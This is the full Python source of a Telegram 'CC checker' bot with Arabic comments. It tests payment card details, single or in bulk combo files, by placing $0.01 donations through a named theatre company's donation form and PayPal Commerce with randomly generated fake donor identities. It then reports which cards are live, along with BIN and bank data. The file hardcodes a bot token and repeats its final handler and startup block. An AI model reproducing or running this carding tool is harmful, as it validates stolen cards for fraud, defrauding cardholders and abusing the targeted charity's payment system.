import telebot
import requests
import json
import threading
import time
import random
import re
import base64
import cloudscraper
from requests_toolbelt.multipart.encoder import MultipartEncoder
from telebot import types
import datetime

# إعدادات أساسية
bot = telebot.TeleBot("8497870641:AAHIa3XwV-NVXpc_Xe3s3z8e8-kMaCcpgNQ", parse_mode="HTML")

# ========== بوابة PayPal Commerce الحقيقية من الملف الأول ==========
def paypal_commerce_gateway(cc):
    start_time = time.time()
    try:
        n, mm, yy, cvc = cc.split("|")
        
        if "20" in yy:
            yy = yy.split("20")[1]
        
        amount = "0.01"
        
        # توليد بيانات عشوائية
        first_names = ["James", "John", "Robert", "Michael", "William", "David", "Richard", "Joseph", "Thomas", "Charles"]
        last_names = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis", "Rodriguez", "Martinez"]
        cities = ["New York", "Los Angeles", "Chicago", "Houston", "Phoenix", "Philadelphia", "San Antonio", "San Diego", "Dallas", "San Jose"]
        states = ["AL", "AK", "AZ", "AR", "CA", "CO", "CT", "DE", "FL", "GA"]
        street_names = ["Main", "Oak", "Pine", "Maple", "Cedar", "Elm", "Washington", "Lake", "Hill", "Park"]
        
        first_name = random.choice(first_names)
        last_name = random.choice(last_names)
        email = f"{first_name.lower()}{last_name.lower()}{random.randint(100, 999)}@gmail.com"
        street_number = random.randint(100, 9999)
        street_name = random.choice(street_names)
        street_type = random.choice(["St", "Ave", "Blvd", "Rd", "Ln"])
        street_address1 = f"{street_number} {street_name} {street_type}"
        street_address2 = f"{random.choice(['Apt', 'Unit', 'Suite'])} {random.randint(1, 999)}"
        city = random.choice(cities)
        state_abbr = random.choice(states)
        zip_code = f"{random.randint(10000, 99999)}"
        
        scraper = cloudscraper.create_scraper()
        r = requests.session()
        r.verify = False

        headers = {
            'authority': 'atlanticcitytheatrecompany.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }

        response = r.get('https://atlanticcitytheatrecompany.com/donations/donate/', headers=headers)

        ssa = re.search(r'name="give-form-hash" value="(.*?)"', response.text).group(1)
        ssa00 = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text).group(1)
        ss000a00 = re.search(r'name="give-form-id" value="(.*?)"', response.text).group(1)

        enc = re.search(r'"data-client-token":"(.*?)"', response.text).group(1)
        decoded_bytes = base64.b64decode(enc)
        dec = decoded_bytes.decode('utf-8')
        au = re.search(r'"accessToken":"(.*?)"', dec).group(1)

        # First AJAX request
        headers = {
            'authority': 'atlanticcitytheatrecompany.com',
            'accept': '*/*',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://atlanticcitytheatrecompany.com',
            'referer': 'https://atlanticcitytheatrecompany.com/donations/donate/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }

        data = {
            'give-honeypot': '',
            'give-form-id-prefix': ssa00,
            'give-form-id': ss000a00,
            'give-form-title': '',
            'give-current-url': 'https://atlanticcitytheatrecompany.com/donations/donate/',
            'give-form-url': 'https://atlanticcitytheatrecompany.com/donations/donate/',
            'give-form-minimum': amount,
            'give-form-maximum': '999999.99',
            'give-form-hash': ssa,
            'give-price-id': 'custom',
            'give-amount': amount,
            'give_stripe_payment_method': '',
            'payment-mode': 'paypal-commerce',
            'give_first': first_name,
            'give_last': last_name,
            'give_email': email,
            'give_comment': '',
            'card_name': f"{first_name} {last_name}",
            'card_exp_month': '',
            'card_exp_year': '',
            'billing_country': 'US',
            'card_address': street_address1,
            'card_address_2': street_address2,
            'card_city': city,
            'card_state': state_abbr,
            'card_zip': zip_code,
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }

        response = r.post(
            'https://atlanticcitytheatrecompany.com/wp-admin/admin-ajax.php',
            headers=headers,
            data=data,
        )

        # Second AJAX request
        multipart_data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, ssa00),
            'give-form-id': (None, ss000a00),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://atlanticcitytheatrecompany.com/donations/donate/'),
            'give-form-url': (None, 'https://atlanticcitytheatrecompany.com/donations/donate/'),
            'give-form-minimum': (None, amount),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, ssa),
            'give-price-id': (None, 'custom'),
            'give-amount': (None, amount),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, first_name),
            'give_last': (None, last_name),
            'give_email': (None, email),
            'give_comment': (None, ''),
            'card_name': (None, f"{first_name} {last_name}"),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'billing_country': (None, 'US'),
            'card_address': (None, street_address1),
            'card_address_2': (None, street_address2),
            'card_city': (None, city),
            'card_state': (None, state_abbr),
            'card_zip': (None, zip_code),
            'give-gateway': (None, 'paypal-commerce'),
        })

        headers = {
            'authority': 'atlanticcitytheatrecompany.com',
            'accept': '*/*',
            'content-type': multipart_data.content_type,
            'origin': 'https://atlanticcitytheatrecompany.com',
            'referer': 'https://atlanticcitytheatrecompany.com/donations/donate/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }

        params = {
            'action': 'give_paypal_commerce_create_order',
        }

        response = r.post(
            'https://atlanticcitytheatrecompany.com/wp-admin/admin-ajax.php',
            params=params,
            headers=headers,
            data=multipart_data,
        )

        mero = response.json()['data']['id']

        # PayPal confirmation request
        headers = {
            'authority': 'cors.api.paypal.com',
            'accept': '*/*',
            'authorization': f'Bearer {au}',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }

        json_data = {
            'payment_source': {
                'card': {
                    'number': n,
                    'expiry': f'20{yy}-{mm}',
                    'security_code': cvc,
                },
            },
        }

        response = r.post(
            f'https://cors.api.paypal.com/v2/checkout/orders/{mero}/confirm-payment-source',
            headers=headers,
            json=json_data,
        )

        # Third AJAX request
        multipart_data2 = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, ssa00),
            'give-form-id': (None, ss000a00),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://atlanticcitytheatrecompany.com/donations/donate/'),
            'give-form-url': (None, 'https://atlanticcitytheatrecompany.com/donations/donate/'),
            'give-form-minimum': (None, amount),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, ssa),
            'give-price-id': (None, 'custom'),
            'give-amount': (None, amount),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, first_name),
            'give_last': (None, last_name),
            'give_email': (None, email),
            'give_comment': (None, ''),
            'card_name': (None, f"{first_name} {last_name}"),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'billing_country': (None, 'US'),
            'card_address': (None, street_address1),
            'card_address_2': (None, street_address2),
            'card_city': (None, city),
            'card_state': (None, state_abbr),
            'card_zip': (None, zip_code),
            'give-gateway': (None, 'paypal-commerce'),
        })

        headers = {
            'authority': 'atlanticcitytheatrecompany.com',
            'accept': '*/*',
            'content-type': multipart_data2.content_type,
            'origin': 'https://atlanticcitytheatrecompany.com',
            'referer': 'https://atlanticcitytheatrecompany.com/donations/donate/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }

        params = {
            'action': 'give_paypal_commerce_approve_order',
            'order': mero,
        }

        response = r.post(
            'https://atlanticcitytheatrecompany.com/wp-admin/admin-ajax.php',
            params=params,
            headers=headers,
            data=multipart_data2,
        )
        
        end_time = time.time()
        processing_time = round(end_time - start_time, 1)
        
        text = response.text

        if 'true' in text:    
            return "𝐂𝐡𝐚𝐫𝐠𝐞𝐝 𝟎.𝟎𝟏﹩ ✅", processing_time
        elif 'INSUFFICIENT_FUNDS' in text:
            return "𝐈𝐧𝐬𝐮𝐟𝐟𝐢𝐜𝐢𝐞𝐧𝐭 𝐅𝐮𝐧𝐝𝐬 ☑️", processing_time
        elif 'CVV2_FAILURE' in text:
            return "𝐂𝐕𝐕 ☑️", processing_time
        else:
            return "𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝 ❌", processing_time
            
    except Exception as e:
        end_time = time.time()
        processing_time = round(end_time - start_time, 1)
        return f"𝐄𝐫𝐫𝐨𝐫: {str(e)}", processing_time

# دوال مساعدة
def reg(text):
    """استخراج بيانات البطاقة من النص"""
    pattern = r'(\d{16})\|(\d{1,2})\|(\d{2,4})\|(\d{3})'
    match = re.search(pattern, text)
    if match:
        card, month, year, cvv = match.groups()
        if len(year) == 4:
            year = year[2:]
        return f"{card}|{month}|{year}|{cvv}"
    return None

def get_bin_info(cc):
    """الحصول على معلومات البن مع معالجة أفضل للأخطاء"""
    try:
        # استخدام عدة مصادر لمعلومات البن
        bin_number = cc[:6]
        
        # المصدر الأول: binlist.net
        try:
            response = requests.get(f'https://lookup.binlist.net/{bin_number}', timeout=5)
            if response.status_code == 200:
                data = response.json()
                bank = data.get('bank', {}).get('name', 'Unknown')
                country = data.get('country', {}).get('name', 'Unknown')
                country_code = data.get('country', {}).get('alpha2', '')
                brand = data.get('scheme', 'Unknown')
                card_type = data.get('type', 'Unknown')
                level = data.get('level', 'Unknown')
                
                # الحصول على العلم بناءً على كود الدولة
                country_flag = get_country_flag(country_code)
                
                # تنسيق معلومات البن
                bin_info = f"𝐁𝐈𝐍 ➜ {level} - {card_type.upper()} - {brand.upper()}"
                
                return {
                    'bank': bank,
                    'country': country,
                    'country_flag': country_flag,
                    'brand': brand,
                    'type': card_type,
                    'level': level,
                    'bin_info': bin_info
                }
        except:
            pass
        
        # معلومات افتراضية بناءً على BIN
        bin_prefix = int(bin_number[:1])
        if bin_prefix == 4:
            brand = "Visa"
            bin_info = "𝐁𝐈𝐍 ➜ UNKNOWN - CREDIT - VISA"
        elif bin_prefix == 5:
            brand = "MasterCard" 
            bin_info = "𝐁𝐈𝐍 ➜ UNKNOWN - CREDIT - MASTERCARD"
        elif bin_prefix == 3:
            brand = "American Express"
            bin_info = "𝐁𝐈𝐍 ➜ UNKNOWN - CREDIT - AMEX"
        elif bin_prefix == 6:
            brand = "Discover"
            bin_info = "𝐁𝐈𝐍 ➜ UNKNOWN - CREDIT - DISCOVER"
        else:
            brand = "Unknown"
            bin_info = "𝐁𝐈𝐍 ➜ UNKNOWN - UNKNOWN - UNKNOWN"
            
        return {
            'bank': 'Unknown',
            'country': 'Unknown', 
            'country_flag': '🏳️',
            'brand': brand,
            'type': 'Unknown',
            'level': 'Unknown',
            'bin_info': bin_info
        }
        
    except Exception as e:
        return {
            'bank': 'Unknown',
            'country': 'Unknown', 
            'country_flag': '🏳️',
            'brand': 'Unknown',
            'type': 'Unknown',
            'level': 'Unknown',
            'bin_info': '𝐁𝐈𝐍 ➜ UNKNOWN - UNKNOWN - UNKNOWN'
        }

def get_country_flag(country_code):
    """الحصول على علم الدولة بناءً على كود الدولة"""
    flags = {
        'US': '🇺🇸', 'CA': '🇨🇦', 'GB': '🇬🇧', 'FR': '🇫🇷', 'DE': '🇩🇪',
        'IT': '🇮🇹', 'ES': '🇪🇸', 'AU': '🇦🇺', 'JP': '🇯🇵', 'CN': '🇨🇳',
        'BR': '🇧🇷', 'IN': '🇮🇳', 'RU': '🇷🇺', 'KR': '🇰🇷', 'MX': '🇲🇽',
        'SA': '🇸🇦', 'AE': '🇦🇪', 'TR': '🇹🇷', 'NL': '🇳🇱', 'SE': '🇸🇪',
        'CH': '🇨🇭', 'NO': '🇳🇴', 'DK': '🇩🇰', 'FI': '🇫🇮', 'BE': '🇧🇪'
    }
    return flags.get(country_code, '🏳️')

# دوال البوت
@bot.message_handler(commands=['start'])
def start(message):
    keyboard = types.InlineKeyboardMarkup()
    btn1 = types.InlineKeyboardButton("📋 𝐂𝐨𝐦𝐦𝐚𝐧𝐝𝐬", callback_data="commands")
    btn2 = types.InlineKeyboardButton("👤 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫", url="https://t.me/minux_rida")
    btn3 = types.InlineKeyboardButton("🔄 𝐂𝐡𝐞𝐜𝐤 𝐂𝐚𝐫𝐝", callback_data="single_check")
    keyboard.add(btn1, btn2)
    keyboard.add(btn3)
    
    welcome_text = "╔════════════════════╗\n"
    welcome_text += "      𝐂𝐂 𝐂𝐇𝐄𝐂𝐊𝐄𝐑 𝐁𝐎𝐓\n" 
    welcome_text += "╚════════════════════╝\n\n"
    welcome_text += f"👋 𝐖𝐞𝐥𝐜𝐨𝐦𝐞 {message.from_user.first_name}\n\n"
    welcome_text += "💳 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 𝐏𝐚𝐲𝐩𝐚𝐥 𝐂𝐨𝐦𝐦𝐞𝐫𝐜𝐞\n"
    welcome_text += "⚡ 𝐅𝐫𝐞𝐞 𝐓𝐨 𝐔𝐬𝐞\n\n"
    welcome_text += "🔹 /cmds - 𝐒𝐡𝐨𝐰 𝐂𝐨𝐦𝐦𝐚𝐧𝐝𝐬\n"
    welcome_text += "🔹 𝐒𝐞𝐧𝐝 𝐂𝐨𝐦𝐛𝐨 𝐅𝐢𝐥𝐞\n"
    welcome_text += "🔹 /pp - 𝐂𝐡𝐞𝐜𝐤 𝐒𝐢𝐧𝐠𝐥𝐞 𝐂𝐚𝐫𝐝\n\n"
    welcome_text += "╔════════════════════╗\n"
    welcome_text += "      @minux_rida\n"
    welcome_text += "╚════════════════════╝"
    
    bot.send_message(message.chat.id, f"<b>{welcome_text}</b>", reply_markup=keyboard)

@bot.message_handler(commands=['cmds'])
def show_commands(message):
    commands_text = "╔════════════════════╗\n"
    commands_text += "      𝐂𝐎𝐌𝐌𝐀𝐍𝐃𝐒 𝐋𝐈𝐒𝐓\n"
    commands_text += "╚════════════════════╝\n\n"
    commands_text += "🔹 𝐏𝐚𝐲𝐏𝐚𝐥 𝐂𝐨𝐦𝐦𝐞𝐫𝐜𝐞:\n"
    commands_text += "<code>/pp 1234567890123456|12|25|123</code>\n\n"
    commands_text += "🔹 𝐂𝐡𝐞𝐜𝐤 𝐂𝐚𝐫𝐝:\n"
    commands_text += "<code>/chk 1234567890123456|12|25|123</code>\n\n"
    commands_text += "🔹 𝐌𝐚𝐬𝐬 𝐂𝐡𝐞𝐜𝐤:\n"
    commands_text += "𝐒𝐞𝐧𝐝 𝐂𝐨𝐦𝐛𝐨 𝐅𝐢𝐥𝐞 (𝐭𝐱𝐭)\n\n"
    commands_text += "💳 𝐅𝐨𝐫𝐦𝐚𝐭: 𝐜𝐜𝐧𝐮𝐦|𝐦𝐦|𝐲𝐲|𝐜𝐯𝐯\n\n"
    commands_text += "⚡ 𝐅𝐫𝐞𝐞 𝐓𝐨 𝐔𝐬𝐞\n\n"
    commands_text += "╔════════════════════╗\n"
    commands_text += "      @minux_rida\n"
    commands_text += "╚════════════════════╝"
    
    bot.send_message(message.chat.id, f"<b>{commands_text}</b>")

@bot.message_handler(commands=['pp', 'chk'])
def handle_single_check(message):
    card_text = message.text.replace('/pp', '').replace('/chk', '').strip()
    card = reg(card_text)
    
    if not card:
        bot.reply_to(message, "❌ 𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐂𝐚𝐫𝐝 𝐅𝐨𝐫𝐦𝐚𝐭\n𝐔𝐬𝐞: /pp 1234567890123456|12|25|123")
        return
    
    msg = bot.reply_to(message, "🔍 𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠 𝐂𝐚𝐫𝐝...")
    
    try:
        result, processing_time = paypal_commerce_gateway(card)
        bin_info = get_bin_info(card.split('|')[0])
        
        # إرسال النتيجة فقط إذا كانت Approved أو Insufficient Funds
        if "𝐂𝐡𝐚𝐫𝐠𝐞𝐝" in result or "𝐈𝐧𝐬𝐮𝐟𝐟𝐢𝐜𝐢𝐞𝐧𝐭" in result:
            response_text = "╔════════════════════╗\n"
            response_text += "      𝐂𝐀𝐑𝐃 𝐑𝐄𝐒𝐔𝐋𝐓\n"
            response_text += "╚════════════════════╝\n\n"
            
            response_text += f"{result}\n\n"
            
            response_text += f"𝐂𝐚𝐫𝐝 ➜ {card}\n"
            response_text += f"𝐆𝐚𝐭𝐞𝐰𝐚𝐲 ➜ 𝐏𝐚𝐲𝐩𝐚𝐥 𝐂𝐡𝐚𝐫𝐠𝐞 𝟎.𝟎𝟏﹩\n"
            
            if "𝐂𝐡𝐚𝐫𝐠𝐞𝐝" in result:
                response_text += f"𝐑𝐞𝐬𝐮𝐥𝐭 ➜ Thank You For Your Donation\n\n"
            else:
                response_text += f"𝐑𝐞𝐬𝐮𝐥𝐭 ➜ {result}\n\n"
            
            response_text += f"{bin_info['bin_info']}\n"
            response_text += f"𝐁𝐚𝐧𝐤 ➜ {bin_info['bank'].upper()}\n"
            response_text += f"𝐂𝐨𝐮𝐧𝐭𝐫𝐲 ➜ {bin_info['country'].upper()} {bin_info['country_flag']}\n\n"
            
            response_text += f"𝐓𝐢𝐦𝐞 {processing_time} 𝐬𝐞𝐜𝐨𝐧𝐝𝐬.\n\n"
            
            response_text += "╔════════════════════╗\n"
            response_text += "      @minux_rida\n"
            response_text += "╚════════════════════╝"
            
            bot.edit_message_text(f"<b>{response_text}</b>", message.chat.id, msg.message_id)
        else:
            bot.edit_message_text("❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝 - 𝐍𝐨 𝐑𝐞𝐬𝐮𝐥𝐭 𝐒𝐞𝐧𝐭", message.chat.id, msg.message_id)
        
    except Exception as e:
        error_msg = f"❌ 𝐄𝐫𝐫𝐨𝐫: {str(e)}"
        bot.edit_message_text(error_msg, message.chat.id, msg.message_id)

@bot.message_handler(content_types=['document'])
def handle_document(message):
    try:
        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        
        with open(f"combo_{message.from_user.id}.txt", "wb") as f:
            f.write(downloaded_file)
        
        keyboard = types.InlineKeyboardMarkup()
        btn1 = types.InlineKeyboardButton("🔹 𝐏𝐚𝐲𝐏𝐚𝐥 𝐂𝐡𝐞𝐜𝐤", callback_data="start_pp_check")
        btn2 = types.InlineKeyboardButton("⏹ 𝐒𝐭𝐨𝐩", callback_data="stop_check")
        keyboard.add(btn1)
        keyboard.add(btn2)
        
        bot.reply_to(message, "✅ 𝐅𝐢𝐥𝐞 𝐑𝐞𝐜𝐞𝐢𝐯𝐞𝐝\n𝐂𝐡𝐨𝐨𝐬𝐞 𝐆𝐚𝐭𝐞𝐰𝐚𝐲:", reply_markup=keyboard)
        
    except Exception as e:
        bot.reply_to(message, f"❌ 𝐄𝐫𝐫𝐨𝐫: {str(e)}")
# متغير للتحكم في الفحص
checking_status = {}
results_list = {}

@bot.callback_query_handler(func=lambda call: True)
def handle_callbacks(call):
    user_id = str(call.from_user.id)
    
    if call.data == "commands":
        show_commands(call.message)
    elif call.data == "single_check":
        bot.send_message(call.message.chat.id, "🔍 𝐒𝐞𝐧𝐝 𝐂𝐚𝐫𝐝 𝐅𝐨𝐫𝐦𝐚𝐭:\n<code>1234567890123456|12|25|123</code>")
    elif call.data == "start_pp_check":
        bot.edit_message_text("🔄 𝐒𝐭𝐚𝐫𝐭𝐢𝐧𝐠 𝐌𝐚𝐬𝐬 𝐂𝐡𝐞𝐜𝐤...", call.message.chat.id, call.message.message_id)
        checking_status[user_id] = True
        results_list[user_id] = []
        threading.Thread(target=check_multiple_cards, args=(call,)).start()
    elif call.data == "stop_check":
        checking_status[user_id] = False
        bot.answer_callback_query(call.id, "⏹ 𝐒𝐭𝐨𝐩𝐩𝐞𝐝")

def send_individual_result(chat_id, card, result, bin_info, processing_time):
    """إرسال نتيجة بطاقة فردية في رسالة منفصلة فقط للنتائج المطلوبة"""
    if "𝐂𝐡𝐚𝐫𝐠𝐞𝐝" in result or "𝐈𝐧𝐬𝐮𝐟𝐟𝐢𝐜𝐢𝐞𝐧𝐭" in result:
        result_text = "╔════════════════════╗\n"
        result_text += "      𝐂𝐀𝐑𝐃 𝐑𝐄𝐒𝐔𝐋𝐓\n"
        result_text += "╚════════════════════╝\n\n"
        
        result_text += f"{result}\n\n"
        
        result_text += f"𝐂𝐚𝐫𝐝 ➜ {card}\n"
        result_text += f"𝐆𝐚𝐭𝐞𝐰𝐚𝐲 ➜ 𝐏𝐚𝐲𝐩𝐚𝐥 𝐂𝐡𝐚𝐫𝐠𝐞 𝟎.𝟎𝟏﹩\n"
        
        if "𝐂𝐡𝐚𝐫𝐠𝐞𝐝" in result:
            result_text += f"𝐑𝐞𝐬𝐮𝐥𝐭 ➜ Thank You For Your Donation\n\n"
        else:
            result_text += f"𝐑𝐞𝐬𝐮𝐥𝐭 ➜ {result}\n\n"
        
        result_text += f"{bin_info['bin_info']}\n"
        result_text += f"𝐁𝐚𝐧𝐤 ➜ {bin_info['bank'].upper()}\n"
        result_text += f"𝐂𝐨𝐮𝐧𝐭𝐫𝐲 ➜ {bin_info['country'].upper()} {bin_info['country_flag']}\n\n"
        
        result_text += f"𝐓𝐢𝐦𝐞 {processing_time} 𝐬𝐞𝐜𝐨𝐧𝐝𝐬.\n\n"
        
        result_text += "╔════════════════════╗\n"
        result_text += "      @minux_rida\n"
        result_text += "╚════════════════════╝"
        
        bot.send_message(chat_id, result_text)

def check_multiple_cards(call):
    user_id = str(call.from_user.id)
    chat_id = call.message.chat.id
    
    try:
        filename = f"combo_{user_id}.txt"
        
        with open(filename, 'r') as f:
            cards = [line.strip() for line in f.readlines() if line.strip()]
        
        total = len(cards)
        charged = 0
        insufficient = 0
        declined = 0
        error = 0
        
        keyboard = types.InlineKeyboardMarkup()
        stop_btn = types.InlineKeyboardButton("⏹ 𝐒𝐭𝐨𝐩", callback_data="stop_check")
        keyboard.add(stop_btn)
        
        # إرسال رسالة بدء الفحص
        start_msg = bot.send_message(chat_id, "🚀 𝐒𝐭𝐚𝐫𝐭𝐢𝐧𝐠 𝐌𝐚𝐬𝐬 𝐂𝐡𝐞𝐜𝐤...")
        
        for i, card_line in enumerate(cards):
            if not checking_status.get(user_id, True):
                break
                
            card = reg(card_line)
            if not card:
                continue
            
            result, processing_time = paypal_commerce_gateway(card)
            bin_info = get_bin_info(card.split('|')[0])
            
            # إرسال نتيجة البطاقة فقط إذا كانت Approved أو Insufficient Funds
            if "𝐂𝐡𝐚𝐫𝐠𝐞𝐝" in result or "𝐈𝐧𝐬𝐮𝐟𝐟𝐢𝐜𝐢𝐞𝐧𝐭" in result:
                send_individual_result(chat_id, card, result, bin_info, processing_time)
            
            # تحديث الإحصائيات
            if "𝐂𝐡𝐚𝐫𝐠𝐞𝐝" in result:
                charged += 1
                results_list[user_id].append(f"✅ {card}")
            elif "𝐈𝐧𝐬𝐮𝐟𝐟𝐢𝐜𝐢𝐞𝐧𝐭" in result:
                insufficient += 1
                results_list[user_id].append(f"💰 {card}")
            elif "𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝" in result:
                declined += 1
            else:
                error += 1
            
            # تحديث رسالة التقدم
            progress = "╔════════════════════╗\n"
            progress += "      𝐂𝐇𝐄𝐂𝐊𝐈𝐍𝐆 𝐒𝐓𝐀𝐓𝐔𝐒\n"
            progress += "╚════════════════════╝\n\n"
            progress += f"📊 𝐏𝐫𝐨𝐠𝐫𝐞𝐬𝐬: {i+1}/{total}\n\n"
            progress += f"𝐂𝐡𝐚𝐫𝐠𝐞𝐝 ✅ : {charged}\n"
            progress += f"𝐈𝐧𝐬𝐮𝐟𝐟𝐢𝐜𝐢𝐞𝐧𝐭 𝐅𝐮𝐧𝐝𝐬 ☑️ : {insufficient}\n"  
            progress += f"𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝 ❌ : {declined}\n"
            progress += f"𝐄𝐫𝐫𝐨𝐫 ⚠️ : {error}\n\n"
            progress += "💳 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 𝐏𝐚𝐲𝐩𝐚𝐥\n\n"
            progress += "╔════════════════════╗\n"
            progress += "      @minux_rida\n"
            progress += "╚════════════════════╝"
            
            try:
                bot.edit_message_text(progress, chat_id, start_msg.message_id, reply_markup=keyboard)
            except:
                pass
            
            time.sleep(3)
        
        # إرسال النتائج النهائية فقط للبطاقات الجيدة
        final_result = "╔════════════════════╗\n"
        final_result += "      𝐅𝐈𝐍𝐀𝐋 𝐑𝐄𝐒𝐔𝐋𝐓𝐒\n"
        final_result += "╚════════════════════╝\n\n"
        final_result += f"📊 𝐅𝐢𝐧𝐚𝐥 𝐒𝐭𝐚𝐭𝐬:\n"
        final_result += f"🔸 𝐓𝐨𝐭𝐚𝐥: {total}\n"
        final_result += f"✅ 𝐂𝐡𝐚𝐫𝐠𝐞𝐝: {charged}\n"
        final_result += f"💰 𝐈𝐧𝐬𝐮𝐟𝐟𝐢𝐜𝐢𝐞𝐧𝐭: {insufficient}\n"
        final_result += f"❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: {declined}\n"  
        final_result += f"⚠️ 𝐄𝐫𝐫𝐨𝐫𝐬: {error}\n\n"
        
        # إرسال قائمة البطاقات الناجحة والحية فقط
        if charged > 0 or insufficient > 0:
            good_cards = "\n".join([r for r in results_list[user_id]])
            if good_cards:
                final_result += "🟢 𝐆𝐨𝐨𝐝 𝐂𝐚𝐫𝐝𝐬:\n" + good_cards + "\n\n"
        
        final_result += "💳 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 𝐏𝐚𝐲𝐩𝐚𝐥 𝐂𝐨𝐦𝐦𝐞𝐫𝐜𝐞\n"
        final_result += "👤 𝐁𝐲: @minux_rida\n\n"
        final_result += "╔════════════════════╗\n"
        final_result += "      @minux_rida\n"
        final_result += "╚════════════════════╝"
        
        bot.send_message(chat_id, f"<b>{final_result}</b>")
        bot.delete_message(chat_id, start_msg.message_id)
        
    except Exception as e:
        error_msg = f"❌ 𝐄𝐫𝐫𝐨𝐫: {str(e)}"
        bot.send_message(chat_id, error_msg)

@bot.message_handler(func=lambda message: True)
def handle_other_messages(message):
    # تجاهل الرسائل العادية في المجموعات
    if message.chat.type in ['group', 'supergroup']:
        # الرد فقط على الأوامر المباشرة
        if message.text and (message.text.startswith('/pp') or message.text.startswith('/chk') or message.text.startswith('/start') or message.text.startswith('/cmds')):
            # سيتم التعامل مع هذه الأوامر تلقائياً بالدوال الأخرى
            pass
        else:
            # تجاهل الرسائل العادية في المجموعات
            return
    
    # في المحادثات الخاصة، التعامل مع جميع الرسائل
    if message.chat.type == 'private':
        if message.text and not message.text.startswith('/'):
            bot.reply_to(message, "🔍 𝐔𝐬𝐞: /pp 1234567890123456|12|25|123")

if __name__ == "__main__":
    print("╔════════════════════╗")
    print("      𝐁𝐎𝐓 𝐒𝐓𝐀𝐑𝐓𝐄𝐃")
    print("╚════════════════════╝")
    print("💳 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 𝐏𝐚𝐲𝐩𝐚𝐥 𝐂𝐨𝐦𝐦𝐞𝐫𝐜𝐞")
    print("⚡ 𝐅𝐫𝐞𝐞 𝐓𝐨 𝐔𝐬𝐞")
    print("🤖 𝐁𝐨𝐭 𝐢𝐬 𝐫𝐮𝐧𝐧𝐢𝐧𝐠...")
    print("📱 𝐆𝐨 𝐭𝐨 𝐓𝐞𝐥𝐞𝐠𝐫𝐚𝐦 𝐚𝐧𝐝 𝐭𝐫𝐲 /start")
    print("╔════════════════════╗")
    print("      @minux_rida")
    print("╚════════════════════╝")
    
    
@bot.message_handler(func=lambda message: True)
def handle_other_messages(message):
    # تجاهل الرسائل العادية في المجموعات
    if message.chat.type in ['group', 'supergroup']:
        # الرد فقط على الأوامر المباشرة
        if message.text and (message.text.startswith('/pp') or message.text.startswith('/chk') or message.text.startswith('/start') or message.text.startswith('/cmds')):
            # سيتم التعامل مع هذه الأوامر تلقائياً بالدوال الأخرى
            pass
        else:
            # تجاهل الرسائل العادية في المجموعات
            return
    
    # في المحادثات الخاصة، التعامل مع جميع الرسائل
    if message.chat.type == 'private':
        if message.text and not message.text.startswith('/'):
            bot.reply_to(message, "🔍 𝐔𝐬𝐞: /pp 1234567890123456|12|25|123")

if __name__ == "__main__":
    print("╔════════════════════╗")
    print("      𝐁𝐎𝐓 𝐒𝐓𝐀𝐑𝐓𝐄𝐃")
    print("╚════════════════════╝")
    print("💳 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 𝐏𝐚𝐲𝐩𝐚𝐥 𝐂𝐨𝐦𝐦𝐞𝐫𝐜𝐞")
    print("⚡ 𝐅𝐫𝐞𝐞 𝐓𝐨 𝐔𝐬𝐞")
    print("🤖 𝐁𝐨𝐭 𝐢𝐬 𝐫𝐮𝐧𝐧𝐢𝐧𝐠...")
    print("📱 𝐆𝐨 𝐭𝐨 𝐓𝐞𝐥𝐞𝐠𝐫𝐚𝐦 𝐚𝐧𝐝 𝐭𝐫𝐲 /start")
    print("╔════════════════════╗")
    print("      @minux_rida")
    print("╚════════════════════╝")    
    
    
    
    try:
        bot.polling(none_stop=True)
    except Exception as e:
        print(f"❌ 𝐄𝐫𝐫𝐨𝐫: {e}")
        time.sleep(5)